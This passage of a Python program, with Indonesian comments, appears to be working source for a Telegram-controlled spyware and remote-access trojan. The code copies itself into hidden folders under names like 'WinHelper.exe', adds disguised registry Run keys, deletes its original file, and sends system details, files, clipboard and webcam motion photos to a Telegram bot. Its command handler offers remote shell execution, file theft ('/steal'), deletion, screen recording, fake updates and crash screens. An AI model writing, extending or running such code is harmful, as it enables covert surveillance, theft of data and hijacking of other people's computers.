        kirim_pesan(f"✅ **ID Bot Berhasil Diganti!**\nLama: `{lama}`\nBaru: `{MY_HOSTNAME}`\n\n_ID baru sudah diterapkan._")
    except:
        kirim_pesan("❌ Gagal menyimpan nama kustom.")

def cmd_fullspec():
    try:
        import platform
        path_spec = os.path.join(folder_name, "System_Spec.txt")
        
        # Ambil data GPU pakai WMIC
        gpu_info = subprocess.check_output('wmic path win32_VideoController get name', shell=True).decode('cp437').split('\n')[1].strip()
        
        spec_data = (
            f"=== SPY BOT HARDWARE REPORT ===\n"
            f"ID BOT      : {MY_HOSTNAME}\n"
            f"TANGGAL     : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
            f"--------------------------------\n"
            f"OPERATING SYSTEM : {platform.system()} {platform.release()} ({platform.version()})\n"
            f"HOSTNAME         : {socket.gethostname()}\n"
            f"PROCESSOR        : {platform.processor()}\n"
            f"CPU CORES        : {psutil.cpu_count(logical=False)} Physical, {psutil.cpu_count(logical=True)} Logical\n"
            f"RAM TOTAL        : {round(psutil.virtual_memory().total / (1024**3), 2)} GB\n"
            f"GPU              : {gpu_info}\n"
            f"DISK TOTAL       : {round(psutil.disk_usage('/').total / (1024**3), 2)} GB\n"
            f"BATERAI          : {psutil.sensors_battery().percent if psutil.sensors_battery() else 'N/A'}%\n"
            f"--------------------------------\n"
        )
        
        with open(path_spec, "w") as f:
            f.write(spec_data)
        
        with open(path_spec, "rb") as f:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID, "caption": "📑 Laporan Spesifikasi Lengkap"}, files={"document": f})
        
        os.remove(path_spec)
    except Exception as e:
        kirim_pesan(f"❌ Gagal membuat laporan spek: {e}")

# --- FITUR GHOST MODE (STEALTH HIDE) ---
def stealth_install():
    try:
        current_exe = sys.executable
        # Lokasi persembunyian 1 (Roaming)
        hide_path1 = os.path.join(os.environ['APPDATA'], "WindowsHealth", "WinHelper.exe")
        # Lokasi persembunyian 2 (Local - Backup)
        hide_path2 = os.path.join(os.environ['LOCALAPPDATA'], "ServiceData", "ServiceTask.exe")

        # Jika kita belum di lokasi persembunyian, mulai migrasi
        if current_exe.lower() != hide_path1.lower() and current_exe.lower() != hide_path2.lower():
            # Buat folder jika belum ada
            for p in [hide_path1, hide_path2]:
                d = os.path.dirname(p)
                if not os.path.exists(d): 
                    try: os.makedirs(d)
                    except: pass
                # Clone file
                import shutil
                try: 
                    if os.path.exists(p): os.remove(p)
                    shutil.copy2(current_exe, p)
                except: pass

            # Daftarkan penyamaran ke Startup (Registry)
            import winreg
            try:
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE) as key:
                    winreg.SetValueEx(key, "WindowsHealthMonitor", 0, winreg.REG_SZ, f'"{hide_path1}"')
            except: pass

            # Perintah hapus diri sendiri (original) dan jalankan yang baru
            # Gunakan /c start agar proses CMD sendiri langsung tertutup setelah memicu perintah
            # Kita tambahkan taskkill jika perlu, tapi timeout biasanya cukup jika script sudah os._exit
            cmd = f'timeout /t 3 > nul & del /f /q "{current_exe}" & start "" "{hide_path1}"'
            subprocess.Popen(cmd, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            os._exit(0)
    except:
        pass

# Jalankan Stealth Install di awal
if getattr(sys, 'frozen', False):
    stealth_install()

def cmd_unhideapp():
    try:
        desktop = os.path.join(os.path.join(os.environ['USERPROFILE']), 'Desktop')
        target_path = os.path.join(desktop, "SPY_BOT_RESTORED.exe")
        current_exe = sys.executable
        
        import shutil
        shutil.copy2(current_exe, target_path)
        
        # Hapus dari Startup
        import winreg
        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE) as key:
                winreg.DeleteValue(key, "WindowsHealthMonitor")
        except: pass
        
        kirim_pesan("✅ **Bot Muncul Kembali!**\nFile telah dipindah ke Desktop sebagai `SPY_BOT_RESTORED.exe`. Bot akan berhenti sekarang.")
        time.sleep(2)
        os._exit(0)
    except Exception as e:
        kirim_pesan(f"❌ Gagal unhide: {e}")

def cmd_cleanbot():
    try:
        kirim_pesan("⚠️ **MENGHAPUS BOT SECARA PERMANEN...**\nSeluruh jejak akan dihapus dalam 5 detik. Selamat tinggal Bos! 🫡")
        time.sleep(3)
        
        # 1. Remove Registry startup entries
        import winreg
        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE) as key:
                winreg.DeleteValue(key, "WindowsHealthMonitor")
        except: pass
        
        current_exe = sys.executable
        hide_path1 = os.path.join(os.environ['APPDATA'], "WindowsHealth", "WinHelper.exe")
        hide_path2 = os.path.join(os.environ['LOCALAPPDATA'], "ServiceData", "ServiceTask.exe")
        
        # 2. Perintah CMD untuk hapus semua file terkait dan exit
        # Kita hapus folder induknya sekalian agar bersih
        folder1 = os.path.dirname(hide_path1)
        folder2 = os.path.dirname(hide_path2)
        
        cmd = f'timeout /t 3 > nul & del /f /q "{current_exe}" & del /f /q "{hide_path1}" & del /f /q "{hide_path2}" & rd /s /q "{folder1}" & rd /s /q "{folder2}"'
        subprocess.Popen(cmd, shell=True)
        os._exit(0)
    except Exception as e:
        kirim_pesan(f"❌ Gagal Self-Destruct: {e}")
        
def cmd_botoff():
    kirim_pesan("🔌 **Mematikan Program Bot...**\nSistem monitoring akan berhenti sekarang.")
    # Brief delay to allow final messages to send
    time.sleep(2)
    # os._exit(0) akan menutup program seketika
    # atau sys.exit() jika ingin memicu atexit secara normal
    os._exit(0)

# --- FITUR POPUP (TEROR PESAN - VERSI TOPMOST) ---
def cmd_popup(teks):
    def show_msg():
        # MB_OK (0x0) | MB_ICONWARNING (0x30) | MB_TOPMOST (0x40000) | MB_SETFOREGROUND (0x10000)
        # Kita tambahkan MB_SYSTEMMODAL (0x1000) agar jendela benar-benar diprioritaskan
        ctypes.windll.user32.MessageBoxW(
            0, 
            teks, 
            "SYSTEM WARNING", 
            0x0 | 0x30 | 0x40000 | 0x10000 | 0x1000
        )
    
    threading.Thread(target=show_msg, daemon=True).start()
    kirim_pesan(f"📩 Pesan popup terkirim & dipaksa muncul di depan: _{teks}_")

def pesan_perpisahan():
    try:
        waktu_off = datetime.now().strftime('%H:%M:%S')
        # Kirim pesan terakhir ke Telegram
        requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                      data={"chat_id": CHAT_ID, 
                            "text": f"👋 **SISTEM OFFLINE / SHUTDOWN**\n━━━━━━━━━━━━━━━\n⏰ Jam: {waktu_off}\n🔌 Bot telah berhenti berjalan.\n\nSampai jumpa lagi, Bos! 🫡"})
    except:
        pass

# Register this function with atexit to send a farewell message on any exit
atexit.register(pesan_perpisahan)

# --- FITUR PROCESS (CEK APLIKASI JALAN) ---
def cmd_process():
    processes = []
    # Ambil 10 proses yang paling banyak pakai RAM
    for proc in sorted(psutil.process_iter(['name', 'cpu_percent']), key=lambda p: p.info['cpu_percent'], reverse=True)[:10]:
        processes.append(f"🔹 {proc.info['name']} ({proc.info['cpu_percent']}%)")
    
    daftar = "\n".join(processes)
    kirim_pesan(f"🖥️ **Top 10 Active Processes:**\n━━━━━━━━━━━━━━━\n{daftar}")

# --- FITUR WIFI (CEK SEKITAR) ---
def cmd_wifi():
    try:
        # Menjalankan perintah CMD untuk scan WiFi
        data = subprocess.check_output(['netsh', 'wlan', 'show', 'networks']).decode('utf-8', errors="backslashreplace")
        # Kita ambil nama SSID saja biar ringkas
        ssids = [line for line in data.split('\n') if "SSID" in line]
        daftar_wifi = "\n".join(ssids[:10]) # Ambil 10 wifi terdekat
        
        if not daftar_wifi:
            daftar_wifi = "❌ Tidak ada WiFi terdeteksi atau Adapter Off."
            
        kirim_pesan(f"📡 **WiFi Terdekat:**\n━━━━━━━━━━━━━━━\n{daftar_wifi}")
    except:
        kirim_pesan("❌ Gagal mengakses adapter WiFi.")

def cmd_popimg(file_id, caption_text):
    def show_window():
        try:
            # 1. Download gambar dari Telegram
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            file_path = file_info['result']['file_path']
            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            img_data = requests.get(download_url).content
            temp_img_path = os.path.join(folder_name, "pop_temp.jpg")
            with open(temp_img_path, 'wb') as f:
                f.write(img_data)

            # 2. Buat Jendela Popup pakai Tkinter
            root = tk.Tk()
            root.title("SYSTEM MESSAGE")
            root.attributes("-topmost", True) # Paksa di depan
            root.geometry("500x600") # Ukuran jendela
            
            # Load dan Resize Gambar biar pas di jendela
            img = Image.open(temp_img_path)
            img.thumbnail((450, 450)) 
            photo = ImageTk.PhotoImage(img)
            
            label_img = tk.Label(root, image=photo)
            label_img.pack(pady=10)
            
            label_text = tk.Label(root, text=caption_text, font=("Arial", 14, "bold"), wraplength=400)
            label_text.pack(pady=10)
            
            btn = tk.Button(root, text="TUTUP", command=root.destroy, bg="red", fg="white", width=20)
            btn.pack(pady=10)
            
            root.mainloop()
            os.remove(temp_img_path) # Hapus temp setelah ditutup
        except Exception as e:
            print(f"Error popimg: {e}")

    threading.Thread(target=show_window, daemon=True).start()
    kirim_pesan("🖼️ Gambar berhasil ditampilkan di layar laptop!")

def cmd_startup():
    try:
        # Get the path of the currently running script or exe
        script_path = os.path.realpath(sys.argv[0])
        # Registry entry name
        app_name = "WindowsMediaService" # Nama disamarkan biar gak curiga
        
        # Registry location for startup entries
        import winreg
        key = winreg.HKEY_CURRENT_USER
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        
        with winreg.OpenKey(key, key_path, 0, winreg.KEY_SET_VALUE) as reg_key:
            # Use pythonw.exe so no CMD window appears at startup
            # sys.executable adalah path python.exe kamu
            pythonw_path = sys.executable.lower().replace("python.exe", "pythonw.exe")
            cmd_value = f'"{pythonw_path}" "{script_path}"'
            
            winreg.SetValueEx(reg_key, app_name, 0, winreg.REG_SZ, cmd_value)
            
        kirim_pesan("✅ **Bot berhasil didaftarkan ke Startup.**\nBot akan otomatis aktif saat laptop dinyalakan.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mendaftarkan startup: {e}")

def cmd_unstartup():
    try:
        import winreg
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        app_name = "WindowsMediaService"
        
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as reg_key:
            winreg.DeleteValue(reg_key, app_name)
            
        kirim_pesan("🗑️ **Bot berhasil dihapus dari Startup.**")
    except FileNotFoundError:
        kirim_pesan("❌ Bot memang tidak terdaftar di Startup.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal menghapus startup: {e}")

import webbrowser

# --- FITUR BUKA WEB ---
def cmd_web(url):
    # Ensure the URL has an http prefix to prevent errors
    if not url.startswith("http"):
        url = "https://" + url
    
    # Membuka browser default laptop ke link tersebut
    webbrowser.open(url)
    kirim_pesan(f"🌐 **Web Berhasil Dibuka:**\nLink: {url}")

# --- FITUR MATIKAN APLIKASI (TASKKILL) ---
def cmd_taskkill(nama_proses):
    try:
        # Menjalankan perintah windows untuk mematikan proses
        # /F artinya Force (paksa), /IM artinya Image Name
        os.system(f"taskkill /F /IM {nama_proses}")
        kirim_pesan(f"💀 **Proses Dimatikan:** `{nama_proses}`")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mematikan `{nama_proses}`: {e}")

def cmd_restart():
    try:
        kirim_pesan("🔄 **Sistem Sedang Merestart...**\nBot akan offline sejenak dan aktif kembali dalam hitungan detik.")
        
        # Get the path of the currently running script or exe
        script_path = os.path.realpath(sys.argv[0])
        
        # Menjalankan instance baru dari script ini
        # Kita gunakan os.startfile agar dia jalan sebagai proses independen
        os.startfile(script_path)
        
        # Memberi jeda sedikit agar pesan terkirim, lalu matikan proses yang lama
        time.sleep(2)
        os._exit(0)
    except Exception as e:
        kirim_pesan(f"❌ Gagal merestart: {e}")

# --- COMMAND POLLING HANDLER ---
# --- POLLING HANDLER (VERSI ANTI-PESAN LAMA) ---
def handle_commands():
    # 1. FLUSH OLD MESSAGES (clear backlog on startup)
    print("[*] Membersihkan antrean pesan lama...")
    last_update_id = 0
    try:
        # Kita panggil update terakhir dengan offset -1 untuk mendapatkan ID terbaru di server
        url_flush = f"https://api.telegram.org/bot{TOKEN}/getUpdates?offset=-1"
        res_flush = requests.get(url_flush, timeout=5).json()
        if res_flush.get("result"):
            # Set last_update_id ke pesan paling baru yang ada di server
            last_update_id = res_flush["result"][0]["update_id"]
            print(f"[+] Berhasil sinkronisasi. ID terakhir: {last_update_id}")
    except Exception as e:
        print(f"[!] Gagal sinkronisasi pesan lama: {e}")

    # Standard command registry
    cmds = {
        "/start": cmd_start,
        "/menu": cmd_start,
        "/screenshot": cmd_screenshot,
        "/battery": cmd_battery, 
        "/log": cmd_log, 
        "/dekam": cmd_dekam, 
        "/alarm": cmd_alarm, 
        "/shutdown": cmd_shutdown, 
        "/joko": cmd_joko,
        "/locate": cmd_locate, 
        "/lock": cmd_lock, 
        "/spec": cmd_spec,
        "/fullspec": cmd_fullspec,
        "/dengar": cmd_dengar, 
        "/process": cmd_process, 
        "/wifi": cmd_wifi,
        "/startup": cmd_startup, 
        "/botoff": cmd_botoff, 
        "/restart": cmd_restart,
        "/clip": cmd_clip,
        "/unhideapp": cmd_unhideapp,
        "/cleanbot": cmd_cleanbot,
        "/bsod": cmd_bsod,
        "/hidetaskbar": cmd_hidetaskbar,
        "/monitoff": cmd_monitoff,
        "/eject": cmd_eject,
        "/fakeupdate": cmd_fakeupdate,
        "/playbeep": cmd_playbeep
    }

    print("[!] Bot siap menerima perintah baru!")

    while True:
        try:
            url = f"https://api.telegram.org/bot{TOKEN}/getUpdates?offset={last_update_id + 1}&timeout=20"
            res = requests.get(url).json()

            for update in res.get("result", []):
                last_update_id = update["update_id"]
                
                # Cek Pesan Teks
                if "message" in update:
                    message = update["message"]
                    user_id = str(message.get("from", {}).get("id", ""))
                    
                    raw_text = message.get("text", "")
                    if not raw_text:
                        raw_text = message.get("caption", "")
                    raw_text = raw_text.strip()

                    if user_id == CHAT_ID:
                        # LOGIKA FILTER TARGET
                        target_id = "ALL"
                        command_text = raw_text
                        
                        # Cek apakah diawali nama PC, misal: "DESKTOP-ABC /screenshot"
                        if " " in raw_text:
                            possible_target = raw_text.split(" ")[0].upper()
                            if possible_target == MY_HOSTNAME or possible_target == "/ALL":
                                target_id = MY_HOSTNAME
                                command_text = " ".join(raw_text.split(" ")[1:])
                            elif possible_target.startswith("/"):
                                # Jika tidak ada prefix target, anggap saja buat semua
                                target_id = "ALL"
                        
                        # Jika target bukan untuk kita, abaikan
                        if target_id != "ALL" and target_id != MY_HOSTNAME:
                            continue

                        # Eksekusi Perintah
                        text = command_text
                        if text.startswith("/say "): cmd_say(text.replace("/say ", ""))
                        elif text.startswith("/popup "): cmd_popup(text.replace("/popup ", ""))
                        elif text.startswith("/web "): cmd_web(text.replace("/web ", ""))
                        elif text.startswith("/cmd "): cmd_shell(text.replace("/cmd ", ""))
                        elif text.startswith("/shell "): cmd_shell(text.replace("/shell ", ""))
                        elif text.startswith("/rename "): cmd_rename(text.replace("/rename ", ""))
                        elif text == "/fullspec": cmd_fullspec()
                        elif text == "/unhideapp": cmd_unhideapp()
                        elif text == "/cleanbot": cmd_cleanbot()
                        elif text.startswith("/ls "): cmd_ls(text.replace("/ls ", "").strip())
                        elif text.startswith("/download "): cmd_download(text.replace("/download ", "").strip())
                        elif text.startswith("/delete "): cmd_delete(text.replace("/delete ", "").strip())
                        elif text.startswith("/screenrec "): cmd_screenrec(text.replace("/screenrec ", "").strip())
                        elif text.startswith("/freeze "): cmd_freeze(text.replace("/freeze ", "").strip())
                        elif text.startswith("/volume "): cmd_volume(text.replace("/volume ", "").strip())
                        elif text.startswith("/steal "): cmd_steal(text.replace("/steal ", "").strip())
                        elif text.startswith("/wallpaper"):
                            if "photo" in message:
                                # Ambil foto dengan resolusi tertinggi (elemen terakhir dalam array photo)
                                file_id = message["photo"][-1]["file_id"]
                                cmd_wallpaper(file_id)
                            elif "document" in message:
                                file_id = message["document"]["file_id"]
                                cmd_wallpaper(file_id)
                            else:
                                kirim_pesan("❌ Kirim gambar/foto (berbentuk file photo) lalu beri caption `/wallpaper`.")
                        elif text.startswith("/crazymouse "): cmd_crazymouse(text.replace("/crazymouse ", "").strip())
                        elif text.startswith("/spamkey "): 
                            try:
                                parts = text.replace("/spamkey ", "").strip().split(" ")
                                if len(parts) >= 2:
                                    cmd_spamkey(parts[0], parts[1])
                                else:
                                    kirim_pesan("❌ Format salah! Gunakan: `/spamkey [huruf] [jumlah]`")
                            except: pass
                        elif text.startswith("/addfile"):
                            if "document" in message:
                                dest = text.replace("/addfile", "").strip()
                                file_id = message["document"]["file_id"]
                                file_name = message["document"].get("file_name", "uploaded_file")
                                if dest:
                                    cmd_addfile(file_id, file_name, dest)
                                else:
                                    kirim_pesan("❌ Format salah! Gunakan: /addfile (folder tujuan) pada caption dokumen.")
                            else:
                                kirim_pesan("❌ Kamu harus mengirim file (Document) bersama caption /addfile (folder tujuan).")
                        elif text in cmds: cmds[text]()

                # Cek Klik Tombol (Callback Query)
                elif "callback_query" in update:
                    callback = update["callback_query"]
                    data = callback["data"]
                    
                    if data == "/clip": cmd_clip()
                    elif data.startswith("/ls "): cmd_ls(data.replace("/ls ", ""))
                    elif data.startswith("QUERY_"):
                        kirim_pesan(f"Silakan ketik manual: `{data.replace('QUERY_', '')}[pesan kamu]`")
                    elif data in cmds: 
                        cmds[data]()
                        
        except Exception as e:
            time.sleep(5)
        time.sleep(1)

        

threading.Thread(target=handle_commands, daemon=True).start()

# --- INITIAL STARTUP ALERT ---
cmd_start()


# --- MAIN LOOP (motion detection) ---
cam = None
prev_frame = None



try:
    while True:
        if fitur_kamera:
            if cam is None or not cam.isOpened():
                cam = cv2.VideoCapture(0)
                time.sleep(2)
            ret, frame = cam.read()
            if not ret: continue

            gray = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
            gray = cv2.GaussianBlur(gray, (21, 21), 0)

            if prev_frame is None:
                prev_frame = gray
                continue

            # Calculate frame difference
            frame_delta = cv2.absdiff(prev_frame, gray)
            thresh = cv2.threshold(frame_delta, 25, 255, cv2.THRESH_BINARY)[1]
            
            # IMPORTANT: Always update prev_frame to avoid comparing against a stale frame
            prev_frame = gray

            if thresh.sum() > 1000000: # Sensitivitas dinaikkan sedikit agar tidak terlalu sensitif
                waktu_skrg = datetime.now()
                teks_jam = waktu_skrg.strftime("%d/%m/%Y %H:%M:%S")
                cv2.putText(frame, teks_jam, (10, frame.shape[0] - 20), cv2.FONT_HERSHEY_SIMPLEX, 0.7, (0, 0, 255), 2)
                
                path_foto = os.path.join(folder_name, f"Gerak_{waktu_skrg.strftime('%H-%M-%S')}.jpg")
                cv2.imwrite(path_foto, frame)
                kirim_foto(path_foto, f"⚠️ Gerakan Terdeteksi!\nJam: {teks_jam}")

                files = [os.path.join(folder_name, f) for f in os.listdir(folder_name) if f.endswith(".jpg")]
                if len(files) > 300: os.remove(min(files, key=os.path.getctime))
        else:
            if cam: cam.release(); cam = None
            prev_frame = None
        time.sleep(1) # Cek per detik agar responsif tapi hemat CPU
except: pass
finally:
    if cam: cam.release()
